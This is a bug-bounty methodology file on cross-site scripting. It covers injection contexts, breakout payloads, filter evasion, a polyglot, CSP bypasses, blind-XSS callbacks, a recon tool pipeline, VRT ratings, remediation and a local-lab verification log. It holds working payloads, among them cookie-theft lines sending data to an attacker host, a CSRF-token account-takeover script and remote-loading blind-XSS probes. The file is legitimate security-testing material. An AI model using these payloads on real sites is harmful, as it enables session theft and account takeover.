# XSS — Full-Method Mastery Notes (reflected / stored / blind + contexts, evasion, CSP, impact, rating, tooling, reporting)

> Companion to `notes/xss-dom.md` (which owns DOM-based XSS, DOM Invader, mXSS, script gadgets, prototype pollution, Trusted Types). This file owns everything else needed to hunt XSS end-to-end as a bug-bounty method. PoC-only, non-destructive, in-scope assets only. Inline `[S#]` → Sources at end; dated/single-sourced/disputed items flagged.

---

## 0. What XSS is, and why hunters chase it

XSS = getting a web app to return attacker-controlled markup/JS that then executes in a *victim's* browser, in the victim's authenticated origin. It defeats the same-origin policy for that page: the attacker's JS runs *as* the victim on the target origin, so it can do anything the victim can do and read anything the victim can read. [S1]

Three delivery classes (the "where does the payload come from" axis):
- **Reflected** — payload is in the *current* HTTP request and echoed into the *immediate* response. Requires delivering a crafted request to the victim (link/redirect). [S2]
- **Stored (persistent / second-order)** — payload is saved server-side and echoed into *later* responses to *other* users. Self-contained; no per-victim delivery needed → higher impact. [S3]
- **DOM-based** — the source→sink flow is entirely client-side JS; the payload may never touch the server (e.g. `location.hash`). See `xss-dom.md`. [S1]

Orthogonal axis — **blind XSS**: a *stored* XSS whose sink renders in a context you can't see (admin panel, support-ticket viewer, log dashboard, mail client). You detect it via an out-of-band callback, not a reflection. (§6)

Why it's a staple: huge attack surface (every reflected/stored input is a candidate), high and demonstrable impact (session/account takeover), and it maps cleanly to Bugcrowd VRT priorities P2–P5 (§7).

---

## 1. The core loop (applies to reflected & stored)

1. **Enumerate every entry point.** URL query params, POST body params, path segments, and *request headers that get reflected/stored*: `Referer`, `User-Agent`, `X-Forwarded-For`, `Origin`, custom headers, cookies, filenames on upload, JSON/XML fields. [S2][S3]
2. **Spray a unique canary.** Short alphanumeric, no special chars (e.g. `zqxk9`). One per entry point so you can tell which reflected. [S1][S2]
3. **Find every reflection/persistence.** Search the response (and, for stored, other pages/other users' views) for the canary. For stored, confirm it *persists* across a fresh request — that's what distinguishes stored from reflected. [S3]
4. **Identify the exact context** the canary lands in (§2). This dictates the breakout.
5. **Probe which characters survive.** Send `< > " ' ` / = ( ) ; { }` and see what comes back raw vs encoded vs stripped. This is the single most important step — it tells you if a naive breakout works or you need evasion (§4).
6. **Build the context-appropriate breakout** (§2), minimal PoC first (`alert(document.domain)`; use `print()` if cross-origin `alert` is blocked in modern Chrome). [S1]
7. **Confirm execution in a real browser**, not just reflection in Repeater. Reflection ≠ execution.
8. **Escalate to real impact** (§5) and **write it up** (§8).

Tooling that automates 1–3: Burp Suite scanner (finds the majority of XSS reliably) [S1]; recon pipeline for reflected params at scale (§9).

---

## 2. Contexts and their breakouts (the heart of manual XSS)

Where your input lands determines the payload. Detect context by looking at the raw HTML around the canary. [S4]

### 2.1 Between HTML tags (e.g. `<p>You searched for: CANARY</p>`)
Simplest. If `<` and `>` pass through:
- `<script>alert(document.domain)</script>`
- If `<script>` is filtered, use an event-firing tag (no interaction): `<img src=1 onerror=alert(document.domain)>`, `<svg onload=alert(document.domain)>`, `<body onload=alert(1)>`. [S4][S5]

### 2.2 Inside an HTML attribute value (e.g. `<input value="CANARY">`)
- If `"` and `>` allowed → break out fully: `"><script>alert(document.domain)</script>` (or `"><img src=x onerror=...>`). [S4]
- If `>` is blocked/encoded but `"` is not → stay in the tag, add an auto-firing handler: `" autofocus onfocus=alert(document.domain) x="` (the trailing `x="` re-forms valid markup). [S4]
- If it's an `href`/`src`-type attribute → `javascript:` URI: `javascript:alert(document.domain)` (needs a click for `<a href>`; check whether the app already wraps it in a clickable element). [S4]
- **Accesskey** trick for anchors: add `accesskey="X" onclick=alert(1)` → fires on a browser keyboard shortcut. (interaction-based; niche) [S4]

### 2.3 Inside a JavaScript string (e.g. `<script>var q = 'CANARY';</script>`)
- Break the string and add a statement: `'-alert(document.domain)-'` or `';alert(document.domain)//`. [S4]
- **Angle brackets often HTML-encoded but quotes not** here — that's why the JS-string breakout works when a naive `<script>` doesn't. If `<` `>` are usable, you can instead close the whole block: `</script><img src=x onerror=alert(1)>`. [S4]
- **App escapes your quote with a backslash** (`\'`)? Escape the escape: send `\';alert(document.domain)//`. The app turns your leading `\` into `\\` (a literal backslash), so the following `'` is *not* escaped and still terminates the string. [S4]
- **Parentheses blocked?** Call without them: `onerror=alert;throw 1` (throw passes its value as the "error" arg to the handler), or `window.onerror=eval;throw'=alert\x281\x29';`. [S4]
- **Only inside a function/handler already?** Sometimes you just need the payload body: e.g. context `onclick="foo('CANARY')"` → `');alert(document.domain)//`.

### 2.4 JavaScript template literal (e.g. `` `...CANARY...` ``)
- No need to break out — `${...}` executes inline: `${alert(document.domain)}`. [S4]

### 2.5 In a URL / redirect sink
- `javascript:alert(document.domain)` where a URL is used as a link target or client-side redirect (modern browsers block `javascript:` in many navigation sinks — falls back to open-redirect; see `xss-dom.md` §3 navigation sinks).

### 2.6 Framework template contexts (client-side template injection)
- **AngularJS** (page has `ng-app`): input in an Angular expression context → `{{constructor.constructor('alert(1)')()}}` (sandbox removed since 1.6). **Flag: legacy AngularJS 1.x only.** [S5]
- **Vue**: `{{constructor.constructor('alert(1)')()}}`-style in `v-` bindings; **React**: only via `dangerouslySetInnerHTML` or a `javascript:` href. (see `xss-dom.md` §3/§7)

> Master rule: **detect context → probe surviving chars → pick the minimal breakout for that context.** Everything else is evasion when chars are filtered.

---

## 3. High-value tags & event handlers (least interaction first)

Prefer payloads that fire with **zero user interaction**. [S5]
- `<svg onload=alert(1)>` — fires on parse.
- `<img src=x onerror=alert(1)>` / `<img src onerror=...>` — fires on load failure (immediate).
- `<body onload=alert(1)>`
- `<iframe src=... onload=alert(1)>`
- `<video><source onerror=alert(1)>` / `<audio src/onerror=alert(1)>`
- `<input autofocus onfocus=alert(1)>` / `<xss onfocus=alert(1) autofocus tabindex=1>`
- `<details ontoggle=alert(1) open>` — fires on parse when `open`.
- `<xss style="animation-name:x" onanimationstart=alert(1)>` with a matching `@keyframes x` — CSS-animation events (`onanimationstart`/`onanimationend`/`ontransitionend`) are less-blocklisted. [S5]
- `<svg><animate onbegin=alert(1) attributeName=x dur=1s>` — SVG animation event.
- Custom/unknown tags (`<xss ...>`) sail past blocklists that only strip known tags. [S5]

Interaction-required (use only when nothing auto-fires): `onclick`, `onmouseover`, `ondblclick`, `onchange`.

---

## 4. Filter / WAF evasion (when chars or keywords are blocked)

Naive blocklists assume fixed encodings, required closing tags, contiguous keywords, single whitespace, and one validation path — break those assumptions. [S6]

**Case & keyword mangling:** `<ScRiPt>`, `oNeRRor`, `<SVG/OnLoad=...>` (case-insensitive HTML/attrs). [S6]

**Whitespace / separators inside tags:** `/`, tab (`%09`), newline (`%0a`), CR (`%0d`), form-feed can replace the space: `<svg/onload=alert(1)>`, `<img/src=x/onerror=alert(1)>`, `<a href="jav&#x09;ascript:alert(1)">`. [S6]

**HTML-entity decoding happens *after* your server-side filter** — encode the dangerous chars as entities and the browser decodes them in-context:
- Decimal (with padding, no semicolon needed in some parsers): `&#0000106...` for `javascript:`. [S6]
- Hex: `&#x6A;&#x61;...`. [S6]
- `&apos;` / `&quot;` / `&lt;` to smuggle quotes/brackets into an already-JS/event context (`&apos;-alert(document.domain)-&apos;`). [S4][S6]

**URL / double-URL / unicode encoding** of `javascript:` schemes and payload chars: `%6A%61...`, `e` for `e` in `window['alert'](1)`. [S6]

**Malformed / relaxed parsing:** `<<SCRIPT>alert(1)//<</SCRIPT>`, `<IMG SRC=# onmouseover=alert(1)>`, `<SCRIPT/SRC=//evil/x.js></SCRIPT>`, `<iframe/src="data:text/html,<svg onload=alert(1)>">`. [S6]

**No-parentheses / no-quotes execution:** `onerror=alert;throw 1`; `String.fromCharCode(88,83,83)`; backtick-tagged templates `alert`1``; `window.onerror=alert;throw'xss'`. [S4][S6]

**data: URI + base64** where a `src`/iframe accepts it: `<iframe src="data:text/html;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">` (decodes to `<svg onload=alert(1)>`). [S6]

**Polyglot** — one payload that executes across many contexts at once, ideal for spraying unknown reflection points. Canonical 144-char polyglot (0xsobky) [S7]:
```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```
It works because: `javascript:` doubles as a URI scheme *and* a JS label; the `/*...*/` run is a multiline comment that also breaks out of quotes/backticks/regex; `oNcliCk=alert()` is an event handler; `%0d%0a` are line-comment + CRLF; the `</style</title</textarea</script` closes common text contexts; the `<svg onload=alert()>` is the fallback HTML-injection. Mixed case dodges case-sensitive filters. [S7]

**Rule:** a WAF/filter block is not a dead end — it's a signal to move down the encoding/parsing ladder. But always confirm the *bypassed* payload actually executes in a browser; many WAF "bypasses" reflect but don't run.

---

## 5. Turning `alert(1)` into real, bounty-worthy impact

`alert(document.domain)` only *proves* arbitrary JS in the target origin (domain shown = scope). Report impact, not an alert box. Escalation options, strongest-first, with their limits: [S8]

1. **Session/cookie theft** → hijack session. `new Image().src='//attacker/c?'+document.cookie` or `fetch('//attacker/c?'+encodeURIComponent(document.cookie))`. **Limits:** `HttpOnly` hides the session cookie from JS; sessions may be IP-bound or short-lived; victim may be logged out. [S8]
2. **Act as the victim via same-origin requests (best when HttpOnly blocks cookie theft).** XSS gives *two-way* same-origin access, so CSRF tokens don't help the defender: read a state-changing form, extract its CSRF token from the response, then submit the change. Classic account takeover: fetch the "change email" form → parse token → POST attacker email → trigger password reset to the new address. [S8]
   ```js
   fetch('/account').then(r=>r.text()).then(t=>{
     const tok=t.match(/name="csrf" value="([^"]+)"/)[1];
     fetch('/account/change-email',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'csrf='+tok+'&email=attacker@evil.com'});
   });
   ```
3. **Password-manager autofill capture.** Inject a fake login form; password managers auto-fill saved creds into the target origin; exfiltrate the field. **Limit:** only victims using autofill. [S8]
4. **Keylogging / phishing overlay / defacement** for lower-tier or supporting impact.

**Safety/RoE for PoC (bake into reports):** demonstrate with a benign marker exfil to *your own* Collaborator/listener, capture only *your own* test-account data, never real users' data, no persistence beyond PoC, respect rate limits. For stored/blind, prefer a payload that only calls home (proves execution + captures context) over one that performs destructive actions.

---

## 6. Blind XSS (stored XSS that fires where you can't see)

The payload lands in a back-office surface (admin panel, support-ticket/CRM viewer, log/SIEM dashboard, invoice/PDF renderer, mail client, analytics). You get **no reflection** — detection is an out-of-band callback. High value because it often lands in a *high-privilege* viewer (non-priv attacker → admin victim = top severity). [S-blind]

**Payload = call home + fingerprint context:**
```html
"><script src=//YOURID.xss.report></script>
"><script src="https://COLLAB-ID.oastify.com"></script>
<img src=x onerror="import('//YOURID.xss.report/m.js')">
```
Hosted listeners (XSS Hunter / xss.report / self-hosted, or Burp Collaborator) capture: firing URL, DOM, cookies (if not HttpOnly), user-agent, referrer, a screenshot — proving where and to whom it fired. [S-blind]

**Where to inject (spray everywhere a human might later read):** signup username / full name / company, contact/support/feedback forms, ticket subjects & bodies, order notes & delivery address, `User-Agent` and `Referer` headers (logged & viewed in analytics/admin), file names on upload, chat messages, coupon/refund reason fields, API fields that surface in internal tooling. [S-blind]

**Method:** seed *one uniquely-tagged* blind payload per field (encode the field name in the callback path, e.g. `//id.xss.report/signup-username`) so when it fires days later you know exactly which input and which viewer. Then wait; correlate the callback → confirmed stored XSS in an internal viewer. Confirm it's not self-XSS (the viewer is a different, privileged user).

**False-positive guard:** a callback proves execution, but verify the *victim context* (whose panel, what privilege) before claiming P2 — the callback metadata (URL/host, cookies, screenshot) is your evidence.

---

## 7. Bugcrowd VRT — how XSS is priced (memorize) [S9]

| XSS entry | VRT priority |
|---|---|
| **Stored**, non-privileged user → *anyone* (`stored.non_admin_to_anyone`) | **P2** |
| Stored, privileged user → *privilege elevation* | P3 |
| Stored, privileged user → *no elevation* | P4 |
| Stored, URL/CSRF-based (`stored.url_based`) | P3 |
| Stored, **self** | P5 |
| **Reflected**, non-self (`reflected.non_self`) | **P3** |
| Reflected, **self** | P5 |
| Referer-based | P4 |
| Off-domain / data-URI | P4 |
| Universal XSS (UXSS, browser-level) | P4 |
| Cookie-based / Flash / IE-only / TRACE | P5 |

Notes: DOM-based XSS isn't a separate VRT node — it inherits reflected vs stored by *delivery*. The VRT explicitly splits XSS by **attacker→victim privilege** because a low-priv user XSS-ing an admin is the worst case (this is exactly the blind-XSS-to-admin scenario → P2+). **Self-XSS is P5 / typically N/A** unless you can chain a delivery vector (e.g. login-CSRF to plant it, or a param that sets the field) to make it fire on another user. Program brief can override VRT. [S9]

---

## 8. Reporting craft (what triage accepts)

A clean XSS report:
1. **Title**: type + location, e.g. "Stored XSS in support-ticket subject (fires in agent console)".
2. **Scope/auth**: asset in-scope, program, test account used.
3. **Steps to reproduce**: exact request(s)/URL, the exact payload, and where it renders. Include a **clickable PoC URL** (reflected) or the **stored injection request** + the page/role where it executes.
4. **Proof of execution**: browser screenshot of `alert(document.domain)`/`print()`, or the Collaborator/XSS-Hunter callback for blind.
5. **Impact**: concrete — session/account takeover narrative, and *who* the victim is (privilege), which sets the VRT priority.
6. **Remediation** (from OWASP, §remediation): context-aware **output encoding** at the sink (HTML-body, HTML-attribute `&#xHH;`, JS `\xHH`/`\uXXXX`, CSS, URL percent-encoding); prefer **safe sinks** (`textContent`, `setAttribute`, `.style.prop`, `encodeURIComponent`) over `innerHTML`/`eval`/inline handlers; **DOMPurify** for rich-text HTML; **CSP** + **Trusted Types** as defense-in-depth (not primary); use the framework's auto-escaping and avoid escape hatches (`dangerouslySetInnerHTML`, `bypassSecurityTrust*`, `v-html`, Lit `unsafeHTML`). [S10]

Pre-submit checklist: reproduced in a clean browser session? Impact stated with victim privilege? PoC benign & non-destructive? Not a duplicate? Not self-XSS with no delivery? Program allows the technique/rate?

---

## 9. Discovery tooling at scale (reflected candidates)

Standard hunter pipeline for *reflected* XSS across a large scope (corroborated across multiple practitioner write-ups — treat exact flags as version-dependent, verify with `--help`): [S11]
```bash
# 1) harvest historical URLs with params
gau target.com | anew urls.txt         # or: waybackurls target.com
# 2) keep XSS-suspect params, dedupe/normalize
cat urls.txt | gf xss | uro > xss-candidates.txt
# 3) find which params reflect
cat xss-candidates.txt | Gxss -c 50 -p canary | tee reflected.txt
#    kxss → shows which special chars are UNfiltered at each reflection
cat xss-candidates.txt | kxss
# 4) discover hidden params
arjun -u "https://target.com/page" -oT arjun.txt
# 5) fire context-aware payloads / DOM checks
dalfox pipe reflected.txt -b https://COLLAB-ID.oastify.com   # blind callback
dalfox url "https://target.com/?q=FUZZ" --deep-domxss
```
- `gau`/`waybackurls` → URL corpus from Wayback/CommonCrawl/AlienVault/URLScan.
- `gf xss` → regex-filters param URLs likely to be injectable; `uro` dedupes.
- `Gxss` → flags params whose value is reflected; `kxss` → flags which of `" ' < > ( )` etc. survive unencoded (the real signal).
- `arjun` → brute-forces hidden params.
- `dalfox` → automated payloading incl. DOM/blind; **always manually reproduce hits in a browser before reporting** (scanner ≠ execution). [S11]
- Burp Suite scanner remains the highest-signal all-rounder; DOM Invader for client-side (see `xss-dom.md`). [S1]

**Injection points beyond query params** to always try: POST bodies, JSON fields, path segments, `Referer`/`User-Agent`/`X-Forwarded-*`/`Origin` headers, cookies, uploaded filenames, and any field that later surfaces in an admin/log view (→ blind, §6).

---

## 10. False positives & pitfalls (method-wide; DOM-specific ones in xss-dom.md §7)

1. **Reflection ≠ execution.** Canary echoes but is HTML-encoded (`&lt;`) or lands in `textContent` → safe. Only markup that parses as a tag/attribute/JS counts.
2. **Self-XSS with no delivery** = P5/N/A. Need a way to fire it on *another* user (stored, URL-param, login-CSRF chain).
3. **Scanner hits that don't fire** (Dalfox/Burp candidate) — reproduce manually with `alert(document.domain)`/`print()`.
4. **`<script>` via innerHTML/DOM doesn't run** — use event markup (see xss-dom.md).
5. **WAF "bypass" that reflects but doesn't execute** — verify in a browser.
6. **CSP neutralizes a real injection** — check `Content-Security-Policy` header first; if strict (`script-src 'self'` + nonce, `object-src 'none'`, no `unsafe-inline`), you need a bypass (§11) or it may only be dangling-markup exfil. Report accordingly.
7. **Cross-origin `alert()` blocked** (Chrome 92+ in sandboxed/iframe contexts) — use `print()` or `document.title=...` as the PoC signal. [S1]
8. **`HttpOnly`** — don't claim cookie theft; pivot to same-origin request forgery (§5.2).
9. **Encoding that's actually safe** — a `+`→space or partial encoding can look bypassable but the browser still treats it inertly; confirm.

---

## 11. CSP: how it blocks XSS and how it's bypassed

CSP restricts which scripts a page may run, so even a working injection may not execute. Read the policy first (`Content-Security-Policy` response header; validate with **Google CSP Evaluator**). [S12]

Weaknesses hunters exploit: [S12][S13]
- **`unsafe-inline` present** → inline handlers/`<script>` just run; effectively no protection for inline XSS.
- **Whitelisted host has a JSONP endpoint** → `"><script src="//whitelisted.com/api/jsonp?callback=alert(1)//"></script>` — script is "from" a trusted origin.
- **Whitelisted host has an open redirect** → chain redirect to another whitelisted domain's JSONP/exploitable script.
- **`strict-dynamic`** → a nonce'd/hashed script can load further scripts; find a script-gadget on the page that appends attacker script (see xss-dom.md §5.2 script gadgets).
- **Weak/reused/predictable nonce** → reuse a leaked nonce on your injected `<script nonce=...>`.
- **Missing `object-src`/`base-uri`** → `<base>` hijack or plugin/object vectors.
- **Script blocked entirely but `img`/DNS allowed** → **dangling-markup exfil** of CSRF tokens/data via `"><img src='//attacker?` (browser sends page bytes up to next quote). Note modern Chrome blocks raw `<`/newline in img URLs, limiting this. [S14]

Report a CSP that's meant to mitigate XSS but is bypassable as part of the XSS finding (raises confidence/impact); a missing/weak CSP alone is usually informational.

---

## Sources
- **[S1]** PortSwigger Web Security Academy — *Cross-site scripting* overview (types, impact, finding/testing, CSP & dangling-markup notes, `print()` PoC). https://portswigger.net/web-security/cross-site-scripting — retrieved 2026-09-20.
- **[S2]** PortSwigger — *Reflected XSS*. https://portswigger.net/web-security/cross-site-scripting/reflected — 2026-09-20.
- **[S3]** PortSwigger — *Stored XSS*. https://portswigger.net/web-security/cross-site-scripting/stored — 2026-09-20.
- **[S4]** PortSwigger — *XSS contexts / exploiting XSS in different contexts* (HTML/attr/JS-string/template-literal/event-handler breakouts, backslash-escape, no-parens). https://portswigger.net/web-security/cross-site-scripting/contexts — 2026-09-20.
- **[S5]** PortSwigger — *XSS cheat sheet* (tags & event handlers, animation events, custom tags). https://portswigger.net/web-security/cross-site-scripting/cheat-sheet — 2026-09-20.
- **[S6]** OWASP — *XSS Filter Evasion Cheat Sheet* (encoding, malformed tags, whitespace, no-parens, data-URI). https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html — living ref, 2026-09-20. **Flag:** several vectors are legacy/IE-specific; use modern ones (svg/img/event) preferentially.
- **[S7]** 0xsobky — *Unleashing an Ultimate XSS Polyglot* (144-char polyglot + rationale). https://github.com/0xsobky/HackVault/wiki/Unleashing-an-Ultimate-XSS-Polyglot — 2026-09-20.
- **[S8]** PortSwigger — *Exploiting cross-site scripting* (cookie theft, password-manager capture, CSRF-token exfil/account takeover, limitations). https://portswigger.net/web-security/cross-site-scripting/exploiting — 2026-09-20.
- **[S-blind]** Corroborated across: Bugcrowd blog *Guide to blind XSS* (title/positioning), multiple disclosed write-ups (signup-field→admin-panel takeover), XSS Hunter/xss.report docs, Burp Collaborator. Retrieved 2026-09-20. **Flag:** individual Medium write-ups are secondary/opinion — used only to corroborate the standard blind-XSS workflow (injection points, callback tooling), which is consistent across them.
- **[S9]** Bugcrowd Vulnerability Rating Taxonomy (JSON, master) — XSS entries & priorities. https://github.com/bugcrowd/vulnerability-rating-taxonomy — 2026-09-20.
- **[S10]** OWASP — *Cross Site Scripting Prevention Cheat Sheet* (context output-encoding rules, safe sinks, DOMPurify, CSP/Trusted Types as defense-in-depth, framework escape-hatches). https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html — living ref, 2026-09-20.
- **[S11]** Reflected-XSS automation pipeline — corroborated across practitioner write-ups (sn00p "XSS automation in bug bounty", HowToHunt XSS, InfoSec Writeups pipelines) + tool READMEs (gau, waybackurls, gf, uro, Gxss, kxss, Arjun, Dalfox). Retrieved 2026-09-20. **Flag:** blog-quality; exact flags version-dependent — verify with each tool's `--help`; the *shape* of the pipeline is consistent across sources.
- **[S12]** PortSwigger — *Content security policy* (directives, whitelist/JSONP/dangling-markup bypass, `report-uri` policy injection). https://portswigger.net/web-security/cross-site-scripting/content-security-policy — 2026-09-20. + Google CSP Evaluator https://csp-evaluator.withgoogle.com/.
- **[S13]** CSP bypass technique roundups (corroboration) — HackTricks CSP bypass, Intigriti/Cobalt/Vaadata CSP-bypass guides. Retrieved 2026-09-20. **Flag:** secondary; multi-sourced agreement on JSONP/whitelist/strict-dynamic/nonce-reuse classes.
- **[S14]** PortSwigger — *Dangling markup injection* (unterminated-attribute data capture, Chrome mitigation). https://portswigger.net/web-security/cross-site-scripting/dangling-markup — 2026-09-20.

---

## 12. Empirical verification (2026-09-21, local lab — see `lab/RESULTS.md`)

All of the following were **run against a real headless Chromium**, not just read from docs. Payload → execution verdict correlated via Playwright `dialog` events / a callback listener.
- **Confirmed executing exactly as documented:** between-tags, attribute-breakout, JS-string breakout (`'-alert()-'`), template-literal `${}`, DOM `hash→innerHTML`, stored, and href `javascript:` (on click). All fired `alert(document.domain)`.
- **Filter bypass confirmed:** a naive case-sensitive blocklist (`script`/`onerror`/`onload`/`alert`) is beaten by case-mangling + a non-listed sink → `<svg OnLoad=confirm(document.domain)>`.
- **CSP confirmed both ways:** `script-src 'self'` **blocks** inline `onload=` (exact console violation), and is **bypassed** by a same-origin JSONP endpoint → `"><script src="/jsonp?callback=alert(document.domain)"></script>`.
- **Blind XSS full chain proven:** payload stored via a "ticket", fired in a privileged `/admin/inbox` I never load myself, and **exfiltrated the session cookie** to the listener (`/beacon?...c=sessionid=SECRET123`, referer=/admin/inbox). This is the non-priv→admin **P2** case.
- **CORRECTION — dangling markup is mitigated in modern Chromium:** the classic `"><img src='//listener?` token-swallow got **no callback**, while a non-swallowing control img fired. Chrome blocks `<img>` URLs that absorbed a raw `<`. Treat img-src dangling exfil as dead vs current Chrome (§10/§5 caveat stands); pivot to other exfil sinks or rely on it only for non-`<`/newline data or non-Chrome engines. [S14 confirmed empirically]
- **CORRECTION — tooling syntax drift caught live:** current **dalfox is v3.2.3** and its CLI changed to **`dalfox url --url '<URL>'`** (the older `dalfox url <URL>` positional form and any `dalfox scan` in old blogs are wrong); it returned `[POC][V][inHTML]` (V = verified) on the lab. `uro` is a **Python/pipx** tool (not Go). macOS has no `timeout` (use `gtimeout`). **Always `--help` before trusting a flag** — this is why the skill encodes verify-then-use, not memorized flags.
- **kxss is the highest-signal reflected-XSS triage tool:** it printed `Unfiltered: [" ' < > $ | ( ) \` : ; { }]` for the vulnerable param — telling you at a glance which breakout chars survive, before you send a single payload.

### Confidence summary
- **Current & multi-sourced:** context breakouts, tags/handlers, filter-evasion classes, exploitation/impact, VRT priorities, remediation, CSP-bypass classes, recon pipeline shape.
- **Dated/legacy — prefer modern equivalents:** many OWASP filter-evasion vectors (IE/Flash/expression()), AngularJS sandbox escapes (1.x only).
- **Secondary/opinion (corroborative only):** blind-XSS write-ups [S-blind], recon-pipeline blogs [S11], CSP-bypass roundups [S13].
